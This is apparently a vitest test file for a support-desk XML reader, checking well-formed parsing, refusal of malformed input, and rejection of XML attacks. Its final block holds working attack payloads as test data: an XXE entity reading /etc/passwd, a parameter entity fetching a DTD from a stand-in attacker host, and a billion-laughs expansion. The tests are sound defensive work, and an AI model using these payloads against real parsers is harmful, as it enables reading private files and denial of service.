// The XML reader of the support-desk parsers (packages/parsers/src/xml.ts): what it reads, what it refuses, and that an attack
// written in XML (an external entity, a billion-laughs expansion) reads nothing and expands nothing. Every refusal is the one
// fixed message; none quotes the file.
import { describe, expect, it } from 'vitest';
import { DESK_XML_MAX_DEPTH } from '../../packages/core/src/config';
import { FileFormatError } from '../../packages/parsers/src';
import { readXml, type XmlElement } from '../../packages/parsers/src/xml';

const MARK = 'SYNTHETIC-PRIVATE';

interface Read {
  root: { name: string; attrs: Readonly<Record<string, string>> };
  children: XmlElement[];
}
function read(text: string): Read {
  const children: XmlElement[] = [];
  const root = readXml(text, (c) => children.push(c));
  return { root, children };
}
const message = (text: string): string => {
  try {
    read(text);
  } catch (e) {
    expect(e).toBeInstanceOf(FileFormatError);
    return (e as Error).message;
  }
  throw new Error('expected a refusal');
};

describe('what the reader reads', () => {
  it('hands each direct child of the root over as it closes, with its descendants, attributes and text', () => {
    const { root, children } = read(
      `<?xml version="1.0" encoding="UTF-8"?>\n<!-- a comment -->\n<unload unload_date="2026-12-01">\n` +
        `  <incident action="INSERT"><number>INC1</number><caller_id display_value="Pat">abc</caller_id><empty/></incident>\n` +
        `  <incident><number>INC2</number></incident>\n</unload>\n`,
    );
    expect(root).toEqual({ name: 'unload', attrs: { unload_date: '2026-12-01' } });
    expect(children.map((c) => c.name)).toEqual(['incident', 'incident']);
    const first = children[0];
    expect(first?.attrs).toEqual({ action: 'INSERT' });
    expect(first?.children.map((c) => [c.name, c.text, c.attrs])).toEqual([
      ['number', 'INC1', {}],
      ['caller_id', 'abc', { display_value: 'Pat' }],
      ['empty', '', {}],
    ]);
  });

  it('decodes the five predefined entities and numeric references, in text and in attributes', () => {
    const { children } = read(`<r><a t="&quot;x&quot; &amp; &apos;y&apos;">1 &lt; 2 &gt; 0 &#65;&#x42; &#x1F600;</a></r>`);
    expect(children[0]?.attrs['t']).toBe(`"x" & 'y'`);
    expect(children[0]?.text).toBe('1 < 2 > 0 AB \u{1F600}');
  });

  it('reads CDATA as it is, single quotes around attributes, a byte order mark, and a root that closes itself', () => {
    expect(read(`\uFEFF<r><a x='1'><![CDATA[<b>&amp;</b>]]></a></r>`).children[0]?.text).toBe('<b>&amp;</b>');
    const lone = read('<r/>');
    expect(lone.root.name).toBe('r');
    expect(lone.children).toEqual([]);
  });

  it('keeps a grandchild with its parent and does not hand it over on its own', () => {
    const { children } = read('<r><a><b><c>deep</c></b></a></r>');
    expect(children).toHaveLength(1);
    expect(children[0]?.children[0]?.children[0]?.text).toBe('deep');
  });

  it('reads a child that closes itself directly under the root', () => {
    expect(read('<r><a/><b/></r>').children.map((c) => c.name)).toEqual(['a', 'b']);
  });
});

describe('what the reader refuses, with one fixed message that quotes nothing', () => {
  const NOT_WELL_FORMED: [string, string][] = [
    ['empty', ''],
    ['only whitespace', '  \n '],
    ['no markup at all', `${MARK} just words`],
    ['an unclosed tag', `<r><a>${MARK}</r>`],
    ['a tag closed by another name', `<r><a>${MARK}</b></r>`],
    ['a root that is never closed', `<r><a>${MARK}</a>`],
    ['a second root', `<r></r><s>${MARK}</s>`],
    ['text after the root', `<r></r>${MARK}`],
    ['text before the root', `${MARK}<r></r>`],
    ['an end tag with no start', `</r>${MARK}`],
    ['an attribute with no value', `<r><a ${MARK}></a></r>`],
    ['an attribute value with no quotes', `<r><a x=${MARK}></a></r>`],
    ['an unterminated attribute value', `<r><a x="${MARK}></a></r>`],
    ['a < inside an attribute value', `<r><a x="<${MARK}"></a></r>`],
    ['a repeated attribute', `<r><a x="1" x="2"></a></r>`],
    ['attributes with no space between them', `<r><a x="1"y="2"></a></r>`],
    ['an unterminated comment', `<r><!-- ${MARK}</r>`],
    ['an unterminated CDATA section', `<r><![CDATA[${MARK}</r>`],
    ['CDATA outside any element', `<![CDATA[${MARK}]]><r/>`],
    ['an unterminated processing instruction', `<?xml ${MARK}`],
    ['a name that is not one', `<r><1a>${MARK}</1a></r>`],
    ['an unterminated tag', `<r><a ${MARK}`],
    ['a character reference to a control character', `<r>&#1;${MARK}</r>`],
    ['a character reference out of range', `<r>&#x110000;${MARK}</r>`],
    ['an ampersand that is no reference', `<r>${MARK} & more</r>`],
    ['a reference with no end', `<r>&amp${MARK}</r>`],
  ];
  it.each(NOT_WELL_FORMED)('%s', (_name, text) => {
    expect(message(text)).not.toContain(MARK);
  });

  it('refuses nesting deeper than DESK_XML_MAX_DEPTH, without a stack overflow however deep the file goes', () => {
    const nest = (n: number): string => '<a>'.repeat(n) + 'x' + '</a>'.repeat(n);
    expect(() => read(nest(DESK_XML_MAX_DEPTH))).not.toThrow();
    expect(() => read(nest(DESK_XML_MAX_DEPTH + 1))).toThrow(FileFormatError);
    expect(() => read(nest(200_000))).toThrow(FileFormatError); // an iterative reader meets the cap long before the stack gives out
  });
});

describe('attacks written in XML read nothing and expand nothing', () => {
  const XXE =
    `<?xml version="1.0"?>\n<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n<r><ticket><subject>&xxe;</subject></ticket></r>`;
  const REMOTE = `<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://attacker.invalid/x.dtd"> %ext;]><r><a/></r>`;
  const LAUGHS =
    `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">` +
    `<!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;"><!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]>` +
    `<lolz><ticket><subject>&lol3;</subject></ticket></lolz>`;

  it.each([
    ['an external entity (XXE)', XXE],
    ['a parameter entity that names a remote file', REMOTE],
    ['a billion-laughs expansion', LAUGHS],
    ['a DOCTYPE with no entity in it', '<!DOCTYPE r><r><a/></r>'],
    ['an ELEMENT declaration outside a DOCTYPE', '<!ELEMENT r ANY><r/>'],
  ])('refuses %s before it reads a record', (_name, text) => {
    const seen: string[] = [];
    expect(() => readXml(text, (c) => seen.push(c.name))).toThrow(FileFormatError);
    expect(seen).toEqual([]);
  });

  it('refuses a reference to an entity it was never told about, so nothing is ever looked up', () => {
    for (const text of ['<r><a>&xxe;</a></r>', '<r><a>&lol9;</a></r>', '<r><a x="&nbsp;"/></r>', '<r>&#x41</r>']) {
      expect(() => read(text), text).toThrow(FileFormatError);
    }
  });

  it('does not grow with the text it expands to: a reference is one character, never a tree', () => {
    const many = '&amp;'.repeat(200_000);
    const { children } = read(`<r><a>${many}</a></r>`);
    expect(children[0]?.text).toBe('&'.repeat(200_000)); // linear in the file, no amplification
  });

  it('puts no part of the file into any refusal', () => {
    for (const text of [XXE, REMOTE, LAUGHS]) expect(message(text)).not.toMatch(/passwd|attacker|lol/);
  });
});
